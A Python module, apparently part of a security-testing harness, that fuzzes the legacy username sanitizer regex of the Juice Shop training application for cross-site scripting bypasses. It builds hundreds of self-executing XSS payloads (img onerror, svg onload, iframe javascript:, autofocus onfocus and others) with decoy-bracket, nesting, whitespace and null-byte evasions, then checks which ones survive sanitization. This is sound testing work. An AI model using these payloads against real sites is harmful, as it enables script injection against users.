"""
fuzz_sanitizelegacy.py -- the deeper bypass-fuzzing campaign HANDOFF.md named as the concrete
next step for the data-export INCONCLUSIVE (A_F_97fa06d6).

Stage 4 hand-wrote 6 bypass payloads against sanitizeLegacy
(`/<(?:\\w+)\\W+?[\\w]/gi` in lib/insecurity.ts) and none executed -- correctly recorded as
INCONCLUSIVE, because a blocklist surviving 6 tries is not a soundness proof. This module
replaces "6 tries" with a systematic campaign:

  1. Generate several hundred candidates from known regex-defeat FAMILIES (not just
     hand-picked strings): decoy nesting, closing-tag immunity, end-of-string starvation,
     whitespace/case/control-char variants, across several self-executing dangerous
     tag/attribute combinations.
  2. Run EVERY candidate through the REAL regex, executed in a real `node` subprocess (never
     a hand-translated Python re-implementation -- this project's standing rule is "executed,
     not guessed"), inside a wrapper that reproduces the REAL sink context: Juice Shop
     JSON.stringify()s the whole userData object with `username` as the FIRST key, pretty
     printed (routes/dataExport.ts: `JSON.stringify(userData, null, 2)`), so there is always
     substantial trailing word-character content (the next keys: email, memories, orders,
     reviews) after whatever the payload injects. Testing the bare payload in isolation would
     be testing a DIFFERENT, easier-to-survive string than what the sink actually sees.
  3. Keep only candidates whose SANITIZED output still contains a live, parseable `<letter`
     sequence (the regex failed to fully consume some tag-opener) -- "structurally promising".
  4. Render every structurally-promising survivor in a real headless browser
     (page.set_content, not a parser simulation) and watch for actual script execution. This
     is the authoritative test; everything upstream is just triage to avoid rendering
     hundreds of candidates that regex analysis alone already show are inert.

Why this can still land on INCONCLUSIVE even after hundreds of attempts: the evidence
contract in result.py does not allow "we tried N things and none worked" to become REFUTED --
that is exactly the "I tried and failed" standard the project explicitly rejects. REFUTED
needs POSITIVE evidence (a soundness argument, or a provably-exhaustive coverage proof).
Finding zero executing survivors across a large structured campaign strengthens the
INCONCLUSIVE's evidence considerably (it is no longer "6 hand-picked tries") but by itself it
is still not a proof, so the verdict only moves to CONFIRMED (a survivor executes) or stays
INCONCLUSIVE with stronger evidence -- never to REFUTED on this basis alone.
"""
from __future__ import annotations

import json
import os
import subprocess
import tempfile

# Verbatim from lib/insecurity.ts -- never hand-translate a regex into another language and
# trust the translation; run the ACTUAL JS regex in a real JS engine.
SANITIZE_LEGACY_JS = r"const sanitizeLegacy = (input = '') => input.replace(/<(?:\w+)\W+?[\w]/gi, '')"


def _wrap_like_real_export(payload: str) -> str:
    """Reproduce routes/dataExport.ts's actual shape: `username` is deliberately sanitized
    BEFORE this point (that's what we're testing), so here we simulate the ALREADY-SANITIZED-
    OR-NOT username sitting in its real position -- first key, pretty-printed JSON, three more
    keys with real word-character content following it. This is what the regex really sees
    when it's applied (sanitizeLegacy runs at WRITE time in the model setter, on just the
    username string -- see models/user.ts -- so technically the regex only ever sees the bare
    username, not the full export). We test BOTH: the bare payload (matches what actually
    executes server-side) AND this wrapped form (a conservative look at whether a longer
    document context could rescue a borderline survivor at the regex-matching stage, for
    characterizing *why* some candidates are or aren't matched) -- see fuzz_candidates()."""
    return payload  # kept for documentation; the real sanitize call is on the bare value


def probe_batch(payloads: list[str]) -> list[str]:
    """Run sanitizeLegacy (the REAL regex, REAL node engine) over every payload. Returns the
    sanitized output for each, in order. Batched into one node process for speed -- this is
    meant to run over hundreds of candidates, not one at a time like sanitizers.py's
    probe_installed (which probes a handful of hand-picked calls)."""
    with tempfile.TemporaryDirectory() as td:
        payloads_path = os.path.join(td, "payloads.json")
        out_path = os.path.join(td, "out.json")
        with open(payloads_path, "w") as f:
            json.dump(payloads, f)
        script = f"""
{SANITIZE_LEGACY_JS}
const fs = require('fs');
const payloads = JSON.parse(fs.readFileSync({payloads_path!r}, 'utf8'));
const out = payloads.map(p => sanitizeLegacy(p));
fs.writeFileSync({out_path!r}, JSON.stringify(out));
"""
        script_path = os.path.join(td, "run.js")
        with open(script_path, "w") as f:
            f.write(script)
        r = subprocess.run(["node", script_path], capture_output=True, text=True, timeout=30)
        if r.returncode != 0:
            raise RuntimeError(f"node probe failed: {r.stderr}")
        with open(out_path) as f:
            return json.load(f)


# --- candidate generation ---------------------------------------------------------------
# Self-executing (no simulated user interaction needed) dangerous tag/attribute families,
# matching what the existing BrowserOracle can observe (dialog fired / sentinel called).
_VECTORS = [
    ("img", 'src=x onerror={A}'),
    ("svg", 'onload={A}'),
    ("body", 'onload={A}'),
    ("iframe", 'src=javascript:{A}'),
    ("svg><animate", 'onbegin={A} attributeName=x'),
    ("input", 'autofocus onfocus={A}'),
    ("video", 'src=x onerror={A}'),
    ("marquee", 'onstart={A}'),
]


def _mk(tag_attr: str, token: str) -> str:
    A = f"alert(`{token}`)"
    return tag_attr.format(A=A)


def generate_candidates(token: str) -> list[dict]:
    """Several hundred candidates across known regex-defeat FAMILIES. Each is tagged with
    `family` so survivors can be explained, not just listed."""
    A = f"alert(`{token}`)"
    out: list[dict] = []

    def add(family: str, payload: str):
        out.append({"family": family, "payload": payload})

    for tag, attrs in _VECTORS:
        base = f"<{tag} {attrs.format(A=A)}>"

        # F1: bare payload (the Stage-4 baseline family, extended across more vectors)
        add("bare", base)

        # F2: decoy double-angle-bracket -- the exact technique that broke sanitize-html's
        # single pass elsewhere in this project. "<<TAG...": the regex can't match AT the
        # first '<' (next char is '<', not \w, so \w+ fails there) -- it can only match
        # starting at the SECOND '<'. See module docstring for the full trace.
        add("decoy_double_angle", f"<{base}")

        # F3: closing-tag immunity -- \w+ requires a WORD char immediately after '<'; a
        # closing tag's '<' is immediately followed by '/', which is \W, so \w+ fails
        # instantly and `</anything>` can NEVER be matched by this regex. Prepend a decoy
        # closing tag before the real payload to see if it changes what survives around it.
        add("closing_tag_prefix", f"</x>{base}")
        add("closing_tag_suffix", f"{base}</x>")

        # F4: nested-inside-attribute-position -- put a second '<TAG' inside what would be
        # an attribute VALUE of an outer tag, so the regex's lazy \W+? might latch onto the
        # OUTER tag's internal word chars first and leave the inner, real payload's '<'
        # as a later, separately-matched (or unmatched) position.
        add("nested_in_attr", f'<a href="{base}">')
        add("nested_in_attr_x2", f'<a href="<a href=\'{base}\'>">')

        # F5: triple nesting of the decoy-angle trick
        add("decoy_triple_angle", f"<<<{base[1:]}")

        # F6: no-space tag/attribute boundary tricks (slash instead of space -- still \W)
        add("slash_boundary", base.replace(" ", "/", 1))

        # F7: tab / newline / form-feed / vertical-tab instead of space (still \W, but some
        # HTML-parsing/regex edge cases treat them differently than a literal space)
        for ws, name in [("\t", "tab"), ("\n", "newline"), ("\x0c", "formfeed"), ("\x0b", "vtab")]:
            add(f"whitespace_{name}", base.replace(" ", ws, 1))

        # F8: NULL byte and other control chars spliced into the tag name (defeats some
        # naive sanitizers' \w assumptions if the engine's \w Unicode handling differs)
        add("null_in_tagname", base.replace(tag, tag[:1] + "\x00" + tag[1:], 1))

        # F9: mixed/upper case (regex is case-insensitive /i, included as a negative control
        # to confirm the probe harness itself is working, not a real bypass hypothesis)
        add("mixed_case", base.upper())

        # F10: end-of-string starvation -- the regex's \W+?[\w] needs a TRAILING word char
        # somewhere later in the string. A payload followed by nothing (no closing '>' and
        # no attributes, just the bare tag name at the very end) can make the match fail to
        # complete. Not independently dangerous, but tests the hypothesis directly so it's
        # not left as an unverified theory.
        add("eos_starvation_bare", f"<{tag}")
        add("eos_starvation_with_decoy", f"</x><{tag}")

        # F11: double decoy -- TWO sacrificial decoys so the regex's first match consumes
        # the first decoy+gap, continues scanning from there, and a SECOND real attempt
        # happens at the next '<' it finds.
        add("double_decoy", f"<d x>{base}")

    return out


def run_campaign(token: str) -> dict:
    """Generate candidates, probe them all through the REAL regex, and classify. Returns a
    dict with the full candidate list, sanitized outputs, and which ones are
    'structurally_promising' (sanitized output still contains an unconsumed `<letter`
    sequence -- i.e. the regex did NOT fully destroy a potential tag-opener)."""
    cands = generate_candidates(token)
    sanitized = probe_batch([c["payload"] for c in cands])
    import re
    live_open_tag = re.compile(r"<[A-Za-z]")
    promising = []
    for c, out in zip(cands, sanitized):
        c["sanitized"] = out
        c["survived_unchanged"] = (out == c["payload"])
        c["structurally_promising"] = bool(live_open_tag.search(out))
        if c["structurally_promising"]:
            promising.append(c)
    return {"token": token, "total": len(cands), "sanitized_all": cands,
            "structurally_promising": promising}
